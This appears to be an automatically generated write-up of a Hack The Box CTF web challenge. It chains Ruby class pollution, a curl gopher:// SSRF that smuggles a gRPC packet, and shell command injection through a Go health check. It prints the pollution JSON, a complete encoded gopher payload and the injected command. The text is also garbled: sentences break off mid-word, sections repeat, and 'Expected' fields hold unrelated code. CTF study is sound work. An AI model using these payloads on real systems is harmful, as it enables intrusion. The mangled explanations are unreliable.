# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-06A9F83E4A6594A9`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: web/web_eldoria_realms/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_eldoria_realms/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Eldoria Realms 09th March 2025 ​Prepared By: 0x3d ​Challenge Author(s): 0x3d ​Difficulty: Medium ​Classification: Official

## Concept

Eldoria Realms 09th March 2025 ​Prepared By: 0x3d ​Challenge Author(s): 0x3d ​Difficulty: Medium ​Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Understanding of Ruby and it's class system
- Understanding of Golang
- Fundamental knowledge of web vulnurabilities
- Good understanding of TCP
- Basic understanding of GRPC

## Tools

curl, wget, netcat, python, file, wireshark, tcpdump

## Phases

### analysis: Ruby class pollution via recursive merge

The code below (abridged for clarity) shows how the server merges the user-supplied JSON with the existing player object:

```ruby
class Adventurer
	@@realm_url = "http://eldoria-realm.htb"

	attr_accessor :name, :age, :attributes

	def self.realm_url
		@@realm_url
	end

	def initialize(name:, age:, attributes:)
		@name = name
		@age = age
		@attributes = attributes
	end

	def merge_with(additional)
		recursive_merge(self, additional)
	end

	private

	def recursive_merge(original, additional, current_obj = original)
    additional.each do |key, value|
      if value.is_a?(Hash)
        if current_obj.respond_to?(key)
          next_obj = current_obj.public_send(key)
          recursive_merge(original, value, next_obj)
        else
          new_object = Object.new
          current_obj.instance_variable_set("@#{key}", new_object)
          current_obj.singleton_class.attr_accessor key
        end
      else
        current_obj.instance_variable_set("@#{key}", value)
        current_obj.singleton_class.attr_accessor key
      end
    end
    original
  end
end
```

### analysis: What is class pollution in Ruby?

Ruby is heavily class-based. When you call object.singleton_class, it creates an implicit, per-object class. But if your code recurses in a way that touches the underlying parent classes—especially by referencing something like superclass—it’s possible to “climb up” the inheritance chain. Attackers can overwrite class-level or even module-level variables. In this application, merge_with uses recursive_merge and is used at /merge-fates with user provided JSON data as input. Crucially, recursive_m

```ruby
post "/merge-fates" do
    content_type :json
    json_input = JSON.parse(request.body.read)
    random_attributes = {
        "class" => ["Warrior", "Mage", "Rogue", "Cleric"].sample,
        "guild" => ["The Unbound", "Order of the Phoenix", "The Fallen", "Guardians of the Realm"].sample,
        "location" => {
            "realm" => "Eldoria",
            "zone" => ["Twilight Fields", "Shadow Woods", "Crystal Caverns", "Flaming Peaks"].sample
        },
        "inventory" => []
    }

    $player = Player.new(
        name: "Valiant Hero",
        age: 21,
        attributes: random_attributes
    )

    $player.merge_with(json_input)
    { 
        status: "Fates merged", 
        player: { 
            name: $player.name, 
            age: $player.age, 
            attributes: $player.attributes 
        } 
    }.to_json
end
```

**Expected:** returns our malicious string.

### analysis: What is class pollution in Ruby? (command 2)

Ruby is heavily class-based. When you call object.singleton_class, it creates an implicit, per-object class. But if your code recurses in a way that touches the underlying parent classes—especially by referencing something like superclass—it’s possible to “climb up” the inheritance chain. Attackers can overwrite class-level or even module-level variables. In this application, merge_with uses recursive_merge and is used at /merge-fates with user provided JSON data as input. Crucially, recursive_m

Documented artifact:
{
  "class": {
    "superclass": {
      "realm_url": "our_url"
    }
  }
}

**Expected:** returns our malicious string.

### analysis: Curl Gopher SSRF leads to smuggling of GRPC packet

Once Adventurer.realm_url is overwritten, calling /connect-realm triggers a call to curl: From the Dockerfile we derive that version 7.70.0 is used, which is vulnerable to cross protocol switching using the gopher:// uri scheme. By setting realm_url to a gopher:// link, we make cURL connect raw TCP to 127.0.0.1:50051. cURL doesn't parse it as HTTP; it sees it as “raw bytes over the gopher protocol,” which we can manipulate to embed an entire plaitext gRPC packet plus data frames.

Documented artifact:
# Install curl with shared library support
RUN wget https://curl.haxx.se/download/curl-7.70.0.tar.gz && \
    tar xfz curl-7.70.0.tar.gz && \
    cd curl-7.70.0/ && \
    ./configure --with-ssl --enable-shared && \
    make -j16 && \
    make install && \
    ldconfig

**Expected:** get "/connect-realm" do
    content_type :json
    if Adventurer.respond_to?(:realm_url)
        realm_url = Adventurer.realm_url
        begin
            uri = URI.parse(realm_url)
            stdout, stderr, status = Open3.capture3("curl", "-o", "/dev/null", "-w", "%{http_code}", uri)
            { status: "HTTP request made", realm_url: realm_url, response_body: stdout }.to_json
        rescue URI::InvalidURIError => e
            { status: "Invalid URL: #{e.message}", realm_url: realm_url }.to_json
        end
    else
        { status: "Failed to access realm URL" }.to_json
    end
end

### exploitation: Command Injection in Go

The final step is possible because CheckHealth calls: Due to an unsanitized command call, by setting port to 1337; cp /flag* /app/eldoria_api/public/flag.txt, the full shell command becomes: Breaking it down: nc -zv 127.0.0.1 1337 attempts a port check (harmless). The ; in the shell command then executes cp /flag* ... to place the flag in a publicly accessible file. Once that’s done, we can retrieve the flag at http://127.0.0.1:1337/flag.txt. Why is this injection possible? Because the Go code b

```go
func (s *server) CheckHealth(ctx context.Context, req *pb.HealthCheckRequest) (*pb.HealthCheckResponse, error) {
	ip := req.Ip
	port := req.Port

	if ip == "" {
		ip = s.ip
	}
	if port == "" {
		port = s.port
	}

	err := healthCheck(ip, port)
	if err != nil {
		return &pb.HealthCheckResponse{Status: "unhealthy"}, nil
	}
	return &pb.HealthCheckResponse{Status: "healthy"}, nil
}

func healthCheck(ip string, port string) error {
	cmd := exec.Command("sh", "-c", "nc -zv "+ip+" "+port)
	output, err := cmd.CombinedOutput()
	if err != nil {
		log.Printf("Health check failed: %v, output: %s", err, output)
		return fmt.Errorf("health check failed: %v", err)
	}

	log.Printf("Health check succeeded: output: %s", output)
	return nil
}
```

**Expected:** gopher://127.0.0.1:50051/_%50%52%49%20%2a%20%48%54%54%50%2f%32%2e%30%0d%0a%0d%0a%53%4d%0d%0a%0d%0a%00%00%00%04%01%00%00%00%00%00%00%7c%01%04%00%00%00%01%83%86%45%98%62%83%77%2a%f9%cd%dc%b7%c6%91%ee%2d%9d%cc%42%b1%7a%72%93%ae%32%8e%84%cf%41%8b%a0%e4%1d%13%9d%09%b8%d8%00%d8%7f%5f%8b%1d%75%d0%62%0d%26%3d%4c%4d%65%64%7a%a5%9a%ca%c9%6d%94%31%21%7b%ad%1d%a6%a2%45%3f%aa%8e%a7%72%d8%83%1e%a5%10%54%ff%6a%4d%65%64%5a%63%b0%15%db%75%70%7f%40%02%74%65%86%4d%83%35%05%b1%1f%40%8e%9a%ca%c8%b0%c8%42%d6%95%8b%51%0f%21%aa%9b%83%9b%d9%ab%00%00%42%00%01%00%00%00%01%00%00%00%00%3d%0a%09%31%32%37%2e%30%2e%30%2e%31%12%30%31%33%33%37%3b%20%63%70%20%2f%66%6c%61%67%2a%20%2f%61%70%70%2f%65%6c%64%6f%72%69%61%5f%61%70%69%2f%70%75%62%6c%69%63%2f%66%6c%61%67%2e%74%78%74

### exploitation: Command Injection in Go (command 2)

The final step is possible because CheckHealth calls: Due to an unsanitized command call, by setting port to 1337; cp /flag* /app/eldoria_api/public/flag.txt, the full shell command becomes: Breaking it down: nc -zv 127.0.0.1 1337 attempts a port check (harmless). The ; in the shell command then executes cp /flag* ... to place the flag in a publicly accessible file. Once that’s done, we can retrieve the flag at http://127.0.0.1:1337/flag.txt. Why is this injection possible? Because the Go code b

```go
cmd := exec.Command("sh", "-c", "nc -zv " + ip + " " + port)
```

**Expected:** gopher://127.0.0.1:50051/_%50%52%49%20%2a%20%48%54%54%50%2f%32%2e%30%0d%0a%0d%0a%53%4d%0d%0a%0d%0a%00%00%00%04%01%00%00%00%00%00%00%7c%01%04%00%00%00%01%83%86%45%98%62%83%77%2a%f9%cd%dc%b7%c6%91%ee%2d%9d%cc%42%b1%7a%72%93%ae%32%8e%84%cf%41%8b%a0%e4%1d%13%9d%09%b8%d8%00%d8%7f%5f%8b%1d%75%d0%62%0d%26%3d%4c%4d%65%64%7a%a5%9a%ca%c9%6d%94%31%21%7b%ad%1d%a6%a2%45%3f%aa%8e%a7%72%d8%83%1e%a5%10%54%ff%6a%4d%65%64%5a%63%b0%15%db%75%70%7f%40%02%74%65%86%4d%83%35%05%b1%1f%40%8e%9a%ca%c8%b0%c8%42%d6%95%8b%51%0f%21%aa%9b%83%9b%d9%ab%00%00%42%00%01%00%00%00%01%00%00%00%00%3d%0a%09%31%32%37%2e%30%2e%30%2e%31%12%30%31%33%33%37%3b%20%63%70%20%2f%66%6c%61%67%2a%20%2f%61%70%70%2f%65%6c%64%6f%72%69%61%5f%61%70%69%2f%70%75%62%6c%69%63%2f%66%6c%61%67%2e%74%78%74

### exploitation: Command Injection in Go (command 3)

The final step is possible because CheckHealth calls: Due to an unsanitized command call, by setting port to 1337; cp /flag* /app/eldoria_api/public/flag.txt, the full shell command becomes: Breaking it down: nc -zv 127.0.0.1 1337 attempts a port check (harmless). The ; in the shell command then executes cp /flag* ... to place the flag in a publicly accessible file. Once that’s done, we can retrieve the flag at http://127.0.0.1:1337/flag.txt. Why is this injection possible? Because the Go code b

```bash
sh -c "nc -zv 127.0.0.1 1337; cp /flag* /app/eldoria_api/public/flag.txt"
```

**Expected:** gopher://127.0.0.1:50051/_%50%52%49%20%2a%20%48%54%54%50%2f%32%2e%30%0d%0a%0d%0a%53%4d%0d%0a%0d%0a%00%00%00%04%01%00%00%00%00%00%00%7c%01%04%00%00%00%01%83%86%45%98%62%83%77%2a%f9%cd%dc%b7%c6%91%ee%2d%9d%cc%42%b1%7a%72%93%ae%32%8e%84%cf%41%8b%a0%e4%1d%13%9d%09%b8%d8%00%d8%7f%5f%8b%1d%75%d0%62%0d%26%3d%4c%4d%65%64%7a%a5%9a%ca%c9%6d%94%31%21%7b%ad%1d%a6%a2%45%3f%aa%8e%a7%72%d8%83%1e%a5%10%54%ff%6a%4d%65%64%5a%63%b0%15%db%75%70%7f%40%02%74%65%86%4d%83%35%05%b1%1f%40%8e%9a%ca%c8%b0%c8%42%d6%95%8b%51%0f%21%aa%9b%83%9b%d9%ab%00%00%42%00%01%00%00%00%01%00%00%00%00%3d%0a%09%31%32%37%2e%30%2e%30%2e%31%12%30%31%33%33%37%3b%20%63%70%20%2f%66%6c%61%67%2a%20%2f%61%70%70%2f%65%6c%64%6f%72%69%61%5f%61%70%69%2f%70%75%62%6c%69%63%2f%66%6c%61%67%2e%74%78%74

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `web/web_eldoria_realms/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_eldoria_realms/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
